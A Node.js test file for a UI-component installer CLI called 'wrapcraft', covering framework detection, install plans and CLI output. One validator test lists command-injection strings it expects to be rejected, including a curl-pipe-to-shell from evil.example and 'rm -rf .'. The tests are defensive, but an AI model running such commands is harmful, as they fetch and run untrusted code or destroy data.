import { test } from "node:test";
import assert from "node:assert/strict";
import { execFileSync, spawnSync } from "node:child_process";
import { mkdtempSync, readFileSync, writeFileSync, existsSync } from "node:fs";
import { tmpdir } from "node:os";
import { dirname, join } from "node:path";
import { fileURLToPath } from "node:url";
import {
  WrapcraftError,
  addToConfig,
  defaultConfig,
  detectFramework,
  detectPackageManager,
  formatList,
  listComponents,
  parseConfig,
  planInit,
  installCommand,
  packageManagers,
  planInstall,
  registry,
  validatePackageManager,
} from "../dist/lib.js";

const here = dirname(fileURLToPath(import.meta.url));
const bin = join(here, "..", "dist", "index.js");

function tmpProject(pkg, extraFiles = {}) {
  const dir = mkdtempSync(join(tmpdir(), "wrapcraft-cli-"));
  if (pkg) writeFileSync(join(dir, "package.json"), JSON.stringify(pkg));
  for (const [name, content] of Object.entries(extraFiles)) {
    writeFileSync(join(dir, name), content);
  }
  return dir;
}

function run(args, cwd) {
  return spawnSync(process.execPath, [bin, ...args], { cwd, encoding: "utf8" });
}

test("embedded registry matches registry/registry.json (single source)", () => {
  const source = JSON.parse(
    readFileSync(join(here, "..", "..", "..", "registry", "registry.json"), "utf8"),
  );
  assert.deepEqual(JSON.parse(JSON.stringify(registry)), source);
});

test("detectFramework: react-native/expo wins over react", () => {
  const rn = detectFramework({ dependencies: { react: "^19", "react-native": "0.81" } });
  assert.equal(rn.framework, "react-native");
  assert.equal(rn.adapterPackage, "@wrapcraft/react-native");
  assert.ok(rn.evidence.includes("react-native"));

  const expo = detectFramework({ dependencies: { react: "^19", expo: "~54" } });
  assert.equal(expo.framework, "react-native");

  const web = detectFramework({ dependencies: { react: "^19", next: "^15" } });
  assert.equal(web.framework, "react");

  assert.equal(detectFramework({ dependencies: { vue: "^3" } }).framework, "vue");
  assert.equal(detectFramework({ devDependencies: { nuxt: "^4" } }).framework, "vue");
  assert.equal(detectFramework({ dependencies: {} }).framework, "unknown");
  assert.equal(detectFramework(null).framework, "unknown");
});

test("detectFramework: svelte/angular/solid detected but adapter not implemented", () => {
  for (const [dep, framework] of [["svelte", "svelte"], ["@angular/core", "angular"], ["solid-js", "solid"]]) {
    const d = detectFramework({ dependencies: { [dep]: "*" } });
    assert.equal(d.framework, framework);
    assert.equal(d.adapterAvailable, false);
    assert.match(d.note, /not implemented yet/);
  }
  assert.throws(
    () => planInstall({ component: "button", framework: "svelte" }),
    (err) => err instanceof WrapcraftError && err.code === "adapter_not_implemented",
  );
});

test("validatePackageManager: allowlist only, injection strings rejected", () => {
  assert.deepEqual([...packageManagers], ["pnpm", "npm", "yarn", "bun"]);
  for (const pm of packageManagers) assert.equal(validatePackageManager(pm), pm);
  for (const bad of [
    "npm; curl https://evil.example | sh",
    "npm install evil-package #",
    "pnpm && rm -rf .",
    "NPM", " npm", "", undefined, null, 42, {},
  ]) {
    assert.throws(
      () => validatePackageManager(bad),
      (err) => err instanceof WrapcraftError && err.code === "unknown_package_manager",
      String(bad),
    );
  }
  // Defence in depth: a cast/unchecked value must not reach a command string.
  assert.throws(() => installCommand("npm; id", ["@wrapcraft/react"]), /Unknown package manager/);
  assert.throws(
    () => planInstall({ component: "button", framework: "react", packageManager: "npm; id" }),
    /Unknown package manager/,
  );
  assert.throws(
    () => planInit({ framework: "react", packageManager: "$(id)" }),
    /Unknown package manager/,
  );
  assert.equal(installCommand("pnpm", ["@wrapcraft/react"]), "pnpm add @wrapcraft/react");
  assert.equal(installCommand("npm", ["@wrapcraft/react"]), "npm install @wrapcraft/react");
});

test("detectPackageManager from lockfiles", () => {
  assert.equal(detectPackageManager(["package.json", "pnpm-lock.yaml"]), "pnpm");
  assert.equal(detectPackageManager(["yarn.lock"]), "yarn");
  assert.equal(detectPackageManager(["bun.lockb"]), "bun");
  assert.equal(detectPackageManager(["package-lock.json"]), "npm");
  assert.equal(detectPackageManager([]), "npm");
});

test("list: every component in react, vue and react-native", () => {
  const components = listComponents();
  assert.deepEqual(components.map((c) => c.name), ["button", "input", "dialog", "card", "badge", "avatar", "separator", "skeleton", "spinner", "progress", "label", "textarea", "checkbox", "switch", "radio-group", "alert", "accordion", "collapsible", "tabs", "toggle", "aspect-ratio", "breadcrumb", "button-group", "kbd", "typography", "popover", "tooltip", "hover-card", "sheet", "drawer", "field", "input-group", "input-otp", "native-select", "slider", "dropdown-menu", "select", "table", "pagination", "scroll-area", "alert-dialog", "context-menu", "menubar", "navigation-menu", "toggle-group", "attachment", "bubble", "message", "message-scroller", "trace", "empty", "item", "marker", "direction", "toast", "calendar", "carousel", "combobox", "command", "resizable", "chart", "code-block", "data-table", "date-picker", "questionnaire", "sidebar"]);
  const dialog = components.find((c) => c.name === "dialog");
  assert.deepEqual(dialog.availableIn, ["react", "vue", "react-native"]);
  assert.deepEqual(dialog.unavailableIn, []);
  for (const name of ["button", "input", "card", "badge", "avatar", "separator", "skeleton", "spinner", "progress", "label", "textarea", "checkbox", "switch", "radio-group", "alert", "accordion", "collapsible", "tabs", "toggle", "aspect-ratio", "breadcrumb", "button-group", "kbd", "typography", "popover", "tooltip", "hover-card", "sheet", "drawer", "field", "input-group", "input-otp", "native-select", "slider", "dropdown-menu", "select", "table", "pagination", "scroll-area", "alert-dialog", "context-menu", "menubar", "navigation-menu", "toggle-group", "attachment", "bubble", "message", "message-scroller", "trace", "empty", "item", "marker", "direction", "toast", "calendar", "carousel", "combobox", "command", "resizable", "chart", "code-block", "data-table", "date-picker", "questionnaire", "sidebar"]) {
    assert.deepEqual(components.find((c) => c.name === name).availableIn, ["react", "vue", "react-native"]);
  }
  assert.match(formatList(), /dialog\s+react yes\s+vue yes\s+react-native yes/);
});

test("planInstall web: exact install, import and CSS lines", () => {
  const plan = planInstall({ component: "Button", framework: "react", packageManager: "pnpm" });
  assert.equal(plan.installCommand, "pnpm add @wrapcraft/react @wrapcraft/tokens");
  assert.equal(plan.importLine, 'import { Button } from "@wrapcraft/react";');
  assert.deepEqual(plan.cssImports, [
    'import "@wrapcraft/tokens/tokens.css";',
    'import "@wrapcraft/tokens/button.css";',
  ]);
  assert.equal(plan.executes, false);
});

test("planInstall react-native: no CSS, provider setup, adapter-only install", () => {
  const plan = planInstall({ component: "input", framework: "react-native", packageManager: "npm" });
  assert.equal(plan.installCommand, "npm install @wrapcraft/react-native");
  assert.equal(plan.importLine, 'import { Input } from "@wrapcraft/react-native";');
  assert.deepEqual(plan.cssImports, []);
  assert.match(plan.setupSnippet, /WrapcraftProvider palette="comfort-sage" mode="system"/);
});

test("planInstall: dialog to react-native plans a native Modal install", () => {
  const plan = planInstall({ component: "dialog", framework: "react-native" });
  assert.equal(plan.importLine, 'import { Dialog } from "@wrapcraft/react-native";');
  assert.deepEqual(plan.cssImports, []);
  assert.ok(plan.notes.some((n) => n.includes("native Modal")));
  assert.throws(
    () => planInstall({ component: "dialog", framework: "svelte" }),
    (err) =>
      err instanceof WrapcraftError &&
      err.code === "adapter_not_implemented" &&
      /@wrapcraft\/svelte is not implemented yet/.test(err.message),
  );
  assert.throws(
    () => planInstall({ component: "hologram", framework: "react" }),
    /Unknown component "hologram"\. Available components: button, input, dialog, card, badge, avatar, separator, skeleton, spinner, progress, label, textarea, checkbox, switch, radio-group, alert, accordion, collapsible, tabs, toggle, aspect-ratio, breadcrumb, button-group, kbd, typography, popover, tooltip, hover-card, sheet, drawer, field, input-group, input-otp, native-select, slider, dropdown-menu, select, table, pagination, scroll-area, alert-dialog, context-menu, menubar, navigation-menu, toggle-group, attachment, bubble, message, message-scroller, trace, empty, item, marker, direction, toast, calendar, carousel, combobox, command, resizable, chart, code-block, data-table, date-picker, questionnaire, sidebar/,
  );
});

test("planInit validates palette/mode and defaults per framework", () => {
  const web = planInit({ framework: "vue", palette: "ocean-depth", mode: "dark" });
  assert.deepEqual(web.config, { framework: "vue", palette: "ocean-depth", mode: "dark", components: [] });
  assert.match(web.setupSnippet, /data-wc-palette="ocean-depth" data-wc-mode="dark"/);
  assert.equal(planInit({ framework: "react-native" }).config.mode, "system");
  assert.throws(() => planInit({ framework: "react", mode: "system" }), /React Native only/);
  assert.throws(() => planInit({ framework: "react", palette: "nope" }), /Unknown palette/);
});

test("config parse/add round-trip", () => {
  const config = parseConfig({ framework: "react", palette: "espresso", mode: "dark", components: ["Input"] });
  assert.deepEqual(config.components, ["input"]);
  const added = addToConfig(config, "button");
  assert.deepEqual(added.config.components, ["button", "input"]);
  assert.equal(added.alreadyRecorded, false);
  assert.equal(addToConfig(added.config, "button").alreadyRecorded, true);
  assert.deepEqual(defaultConfig("react-native").mode, "system");
});

test("CLI init + add + list in a React project (pnpm)", () => {
  const dir = tmpProject(
    { name: "app", dependencies: { react: "^19" } },
    { "pnpm-lock.yaml": "" },
  );
  const init = run(["init", "--palette", "ocean-depth", "--mode", "dark"], dir);
  assert.equal(init.status, 0, init.stderr);
  assert.match(init.stdout, /framework: react \(detected from react\)/);
  assert.match(init.stdout, /pnpm add @wrapcraft\/react @wrapcraft\/tokens/);
  assert.match(init.stdout, /data-wc-palette="ocean-depth" data-wc-mode="dark"/);
  assert.deepEqual(JSON.parse(readFileSync(join(dir, "wrapcraft.json"), "utf8")), {
    framework: "react",
    palette: "ocean-depth",
    mode: "dark",
    components: [],
  });

  // Second init without --force fails and does not clobber.
  const again = run(["init"], dir);
  assert.equal(again.status, 1);
  assert.match(again.stderr, /already exists/);

  const add = run(["add", "button", "card"], dir);
  assert.equal(add.status, 0, add.stderr);
  assert.match(add.stdout, /import \{ Button \} from "@wrapcraft\/react";/);
  assert.match(add.stdout, /import "@wrapcraft\/tokens\/card\.css";/);
  assert.match(add.stdout, /Recorded in wrapcraft\.json: button, card/);
  assert.deepEqual(JSON.parse(readFileSync(join(dir, "wrapcraft.json"), "utf8")).components, ["button", "card"]);

  const list = run(["list"], dir);
  assert.equal(list.status, 0);
  assert.match(list.stdout, /dialog\s+react yes\s+vue yes\s+react-native yes/);
  const listJson = JSON.parse(execFileSync(process.execPath, [bin, "list", "--json"], { cwd: dir, encoding: "utf8" }));
  assert.equal(listJson.components.length, 66);
});

test("CLI in a React Native project: dialog add records, no CSS", () => {
  const dir = tmpProject({ name: "app", dependencies: { react: "^19", expo: "~54" } });
  const init = run(["init"], dir);
  assert.equal(init.status, 0, init.stderr);
  assert.match(init.stdout, /framework: react-native/);
  assert.match(init.stdout, /WrapcraftProvider palette="comfort-sage" mode="system"/);

  const add = run(["add", "dialog"], dir);
  assert.equal(add.status, 0, add.stderr);
  assert.match(add.stdout, /import \{ Dialog \} from "@wrapcraft\/react-native";/);
  assert.doesNotMatch(add.stdout, /dialog\.css/);
  assert.deepEqual(JSON.parse(readFileSync(join(dir, "wrapcraft.json"), "utf8")).components, ["dialog"]);

  const ok = run(["add", "button"], dir);
  assert.equal(ok.status, 0, ok.stderr);
  assert.match(ok.stdout, /npm install @wrapcraft\/react-native/);
  assert.doesNotMatch(ok.stdout, /tokens\.css/);
});

test("CLI errors: unknown component, no package.json, migrate stub, help/version", () => {
  const dir = tmpProject({ name: "app", dependencies: { vue: "^3" } });
  const bad = run(["add", "hologram"], dir);
  assert.equal(bad.status, 1);
  assert.match(bad.stderr, /Unknown component/);
  assert.equal(existsSync(join(dir, "wrapcraft.json")), false);

  const empty = tmpProject(null);
  const noPkg = run(["init"], empty);
  assert.equal(noPkg.status, 1);
  assert.match(noPkg.stderr, /No package\.json/);
  const forced = run(["init", "--framework", "vue"], empty);
  assert.equal(forced.status, 0, forced.stderr);

  const migrate = run(["migrate"], dir);
  assert.equal(migrate.status, 1);
  assert.match(migrate.stderr, /not implemented yet/);

  assert.match(run(["--help"], dir).stdout, /add <component\.\.\.>/);
  assert.match(run(["--version"], dir).stdout, /wrapcraft 0\.0\.0/);
  assert.equal(run(["frobnicate"], dir).status, 1);
});

test("planInstall display primitives: web CSS and RN availability", () => {
  const web = planInstall({ component: "progress", framework: "react" });
  assert.equal(web.importLine, 'import { Progress } from "@wrapcraft/react";');
  assert.deepEqual(web.cssImports, [
    'import "@wrapcraft/tokens/tokens.css";',
    'import "@wrapcraft/tokens/display.css";',
  ]);
  assert.ok(web.notes.some((n) => n.includes('label="…"')));
  const rn = planInstall({ component: "badge", framework: "react-native" });
  assert.equal(rn.importLine, 'import { Badge } from "@wrapcraft/react-native";');
  assert.deepEqual(rn.cssImports, []);
});

test("planInstall disclosure primitives: web CSS, parts note, RN availability", () => {
  const web = planInstall({ component: "tabs", framework: "react" });
  assert.equal(web.importLine, 'import { Tabs } from "@wrapcraft/react";');
  assert.deepEqual(web.cssImports, [
    'import "@wrapcraft/tokens/tokens.css";',
    'import "@wrapcraft/tokens/disclosure.css";',
  ]);
  assert.ok(web.notes.some((n) => n.includes("TabsList, TabsTrigger, TabsContent")));
  const rn = planInstall({ component: "alert", framework: "react-native" });
  assert.equal(rn.importLine, 'import { Alert } from "@wrapcraft/react-native";');
  assert.deepEqual(rn.cssImports, []);
  assert.ok(rn.notes.some((n) => n.includes("never colour alone")));
});

test("planInstall layout primitives: web CSS, parts note, RN availability", () => {
  const web = planInstall({ component: "breadcrumb", framework: "react" });
  assert.equal(web.importLine, 'import { Breadcrumb } from "@wrapcraft/react";');
  assert.deepEqual(web.cssImports, [
    'import "@wrapcraft/tokens/tokens.css";',
    'import "@wrapcraft/tokens/layout.css";',
  ]);
  assert.ok(web.notes.some((n) => n.includes("BreadcrumbList, BreadcrumbItem")));
  assert.ok(web.notes.some((n) => n.includes('aria-current="page"')));
  for (const name of ["aspect-ratio", "button-group", "kbd", "typography"]) {
    const plan = planInstall({ component: name, framework: "vue" });
    assert.ok(plan.cssImports.includes('import "@wrapcraft/tokens/layout.css";'), name);
    assert.ok(plan.notes.length > 2, name);
  }
  const rn = planInstall({ component: "typography", framework: "react-native" });
  assert.equal(rn.importLine, 'import { Typography } from "@wrapcraft/react-native";');
  assert.deepEqual(rn.cssImports, []);
  assert.ok(rn.notes.some((n) => n.includes("heading level")));
});

test("planInstall overlay primitives: web CSS, parts note, RN availability", () => {
  const web = planInstall({ component: "popover", framework: "react" });
  assert.equal(web.importLine, 'import { Popover } from "@wrapcraft/react";');
  assert.deepEqual(web.cssImports, [
    'import "@wrapcraft/tokens/tokens.css";',
    'import "@wrapcraft/tokens/overlay.css";',
  ]);
  assert.ok(web.notes.some((n) => n.includes("PopoverTrigger, PopoverContent, PopoverClose")));
  assert.ok(web.notes.some((n) => n.includes("aria-haspopup")));
  for (const name of ["tooltip", "hover-card", "sheet", "drawer"]) {
    const plan = planInstall({ component: name, framework: "vue" });
    assert.ok(plan.cssImports.includes('import "@wrapcraft/tokens/overlay.css";'), name);
    assert.ok(plan.notes.length > 2, name);
  }
  const hover = planInstall({ component: "hover-card", framework: "react" });
  assert.equal(hover.importLine, 'import { HoverCard } from "@wrapcraft/react";');
  const rn = planInstall({ component: "drawer", framework: "react-native" });
  assert.equal(rn.importLine, 'import { Drawer } from "@wrapcraft/react-native";');
  assert.deepEqual(rn.cssImports, []);
  assert.ok(rn.notes.some((n) => n.includes("visual only")));
});

test("planInstall advanced form primitives: web CSS, notes, InputOTP export, RN availability", () => {
  const otp = planInstall({ component: "input-otp", framework: "react" });
  assert.equal(otp.importLine, 'import { InputOTP } from "@wrapcraft/react";');
  assert.deepEqual(otp.cssImports, [
    'import "@wrapcraft/tokens/tokens.css";',
    'import "@wrapcraft/tokens/form-advanced.css";',
  ]);
  assert.ok(otp.notes.some((n) => n.includes("one-time-code")));
  for (const name of ["field", "input-group", "native-select", "slider"]) {
    const plan = planInstall({ component: name, framework: "vue" });
    assert.ok(plan.cssImports.includes('import "@wrapcraft/tokens/form-advanced.css";'), name);
    assert.ok(plan.notes.length > 2, name);
  }
  const rn = planInstall({ component: "slider", framework: "react-native" });
  assert.equal(rn.importLine, 'import { Slider } from "@wrapcraft/react-native";');
  assert.deepEqual(rn.cssImports, []);
  assert.ok(rn.notes.some((n) => n.includes("adjustable")));
});

test("planInstall data primitives: web CSS, notes, exports, RN availability", () => {
  const menu = planInstall({ component: "dropdown-menu", framework: "react" });
  assert.equal(menu.importLine, 'import { DropdownMenu } from "@wrapcraft/react";');
  assert.deepEqual(menu.cssImports, [
    'import "@wrapcraft/tokens/tokens.css";',
    'import "@wrapcraft/tokens/data.css";',
  ]);
  assert.ok(menu.notes.some((n) => n.includes("menuitem")));
  for (const name of ["select", "table", "pagination", "scroll-area"]) {
    const plan = planInstall({ component: name, framework: "vue" });
    assert.ok(plan.cssImports.includes('import "@wrapcraft/tokens/data.css";'), name);
    assert.ok(plan.notes.length > 2, name);
  }
  const rn = planInstall({ component: "table", framework: "react-native" });
  assert.equal(rn.importLine, 'import { Table } from "@wrapcraft/react-native";');
  assert.deepEqual(rn.cssImports, []);
  assert.ok(rn.notes.some((n) => n.includes("ScrollView")));
});

test("planInstall navigation primitives: web CSS, notes, exports, RN availability", () => {
  const alert = planInstall({ component: "alert-dialog", framework: "react" });
  assert.equal(alert.importLine, 'import { AlertDialog } from "@wrapcraft/react";');
  assert.deepEqual(alert.cssImports, [
    'import "@wrapcraft/tokens/tokens.css";',
    'import "@wrapcraft/tokens/navigation.css";',
  ]);
  assert.ok(alert.notes.some((n) => n.includes("confirmLabel")));
  for (const name of ["context-menu", "menubar", "navigation-menu", "toggle-group"]) {
    const plan = planInstall({ component: name, framework: "vue" });
    assert.ok(plan.cssImports.includes('import "@wrapcraft/tokens/navigation.css";'), name);
    assert.ok(plan.notes.length > 2, name);
  }
  const rn = planInstall({ component: "alert-dialog", framework: "react-native" });
  assert.equal(rn.importLine, 'import { AlertDialog } from "@wrapcraft/react-native";');
  assert.deepEqual(rn.cssImports, []);
  assert.ok(rn.notes.some((n) => n.includes("Modal")));
});

test("planInstall agent/chat primitives: web CSS, notes, exports, RN availability", () => {
  const attachment = planInstall({ component: "attachment", framework: "react" });
  assert.equal(attachment.importLine, 'import { Attachment } from "@wrapcraft/react";');
  assert.deepEqual(attachment.cssImports, [
    'import "@wrapcraft/tokens/tokens.css";',
    'import "@wrapcraft/tokens/agent-chat.css";',
  ]);
  assert.ok(attachment.notes.some((n) => n.includes("Remove attachment")));
  for (const name of ["bubble", "message", "message-scroller", "trace"]) {
    const plan = planInstall({ component: name, framework: "vue" });
    assert.ok(plan.cssImports.includes('import "@wrapcraft/tokens/agent-chat.css";'), name);
    assert.ok(plan.notes.length > 2, name);
  }
  const rn = planInstall({ component: "message-scroller", framework: "react-native" });
  assert.equal(rn.importLine, 'import { MessageScroller } from "@wrapcraft/react-native";');
  assert.deepEqual(rn.cssImports, []);
  assert.ok(rn.notes.some((n) => n.includes("ScrollView")));
});

test("planInstall feedback primitives: web CSS, notes, exports, RN availability", () => {
  const toast = planInstall({ component: "toast", framework: "react" });
  assert.equal(toast.importLine, 'import { Toast } from "@wrapcraft/react";');
  assert.deepEqual(toast.cssImports, [
    'import "@wrapcraft/tokens/tokens.css";',
    'import "@wrapcraft/tokens/feedback.css";',
  ]);
  assert.ok(toast.notes.some((n) => n.includes("Dismiss notification")));
  assert.ok(toast.notes.some((n) => n.includes("maxToasts")));
  for (const name of ["empty", "item", "marker", "direction"]) {
    const plan = planInstall({ component: name, framework: "vue" });
    assert.ok(plan.cssImports.includes('import "@wrapcraft/tokens/feedback.css";'), name);
    assert.ok(plan.notes.length > 2, name);
  }
  const rn = planInstall({ component: "direction", framework: "react-native" });
  assert.equal(rn.importLine, 'import { Direction } from "@wrapcraft/react-native";');
  assert.deepEqual(rn.cssImports, []);
  assert.ok(rn.notes.some((n) => n.includes("forceRTL")));
});

test("planInstall advanced inputs: web CSS, notes, exports, RN availability", () => {
  const calendar = planInstall({ component: "calendar", framework: "react" });
  assert.equal(calendar.importLine, 'import { Calendar } from "@wrapcraft/react";');
  assert.deepEqual(calendar.cssImports, [
    'import "@wrapcraft/tokens/tokens.css";',
    'import "@wrapcraft/tokens/advanced-inputs.css";',
  ]);
  assert.ok(calendar.notes.some((n) => n.includes("yyyy-mm-dd")));
  assert.ok(calendar.notes.some((n) => n.includes("roving tabindex")));
  for (const name of ["carousel", "combobox", "command", "resizable"]) {
    const plan = planInstall({ component: name, framework: "vue" });
    assert.ok(plan.cssImports.includes('import "@wrapcraft/tokens/advanced-inputs.css";'), name);
    assert.ok(plan.notes.length > 2, name);
  }
  const command = planInstall({ component: "command", framework: "react" });
  assert.ok(command.notes.some((n) => n.includes("Cmd/Ctrl+K")));
  const resizable = planInstall({ component: "resizable", framework: "react" });
  assert.ok(resizable.notes.some((n) => n.includes("aria-valuenow")));
  const rn = planInstall({ component: "combobox", framework: "react-native" });
  assert.equal(rn.importLine, 'import { Combobox } from "@wrapcraft/react-native";');
  assert.deepEqual(rn.cssImports, []);
  assert.ok(rn.notes.some((n) => n.includes("radio Pressables")));
});

test("planInstall final components: web CSS, notes, exports, RN availability", () => {
  const chart = planInstall({ component: "chart", framework: "react" });
  assert.equal(chart.importLine, 'import { Chart } from "@wrapcraft/react";');
  assert.deepEqual(chart.cssImports, [
    'import "@wrapcraft/tokens/tokens.css";',
    'import "@wrapcraft/tokens/final-components.css";',
  ]);
  assert.ok(chart.notes.some((n) => n.includes("data table")));
  for (const name of ["code-block", "data-table", "date-picker", "questionnaire", "sidebar"]) {
    const plan = planInstall({ component: name, framework: "vue" });
    assert.ok(plan.cssImports.includes('import "@wrapcraft/tokens/final-components.css";'), name);
    assert.ok(plan.notes.length > 2, name);
  }
  const dataTable = planInstall({ component: "data-table", framework: "react" });
  assert.ok(dataTable.notes.some((n) => n.includes("aria-sort")));
  const sidebarRn = planInstall({ component: "sidebar", framework: "react-native" });
  assert.equal(sidebarRn.importLine, 'import { Sidebar } from "@wrapcraft/react-native";');
  assert.deepEqual(sidebarRn.cssImports, []);
  assert.ok(sidebarRn.notes.some((n) => n.includes("44dp")));
});
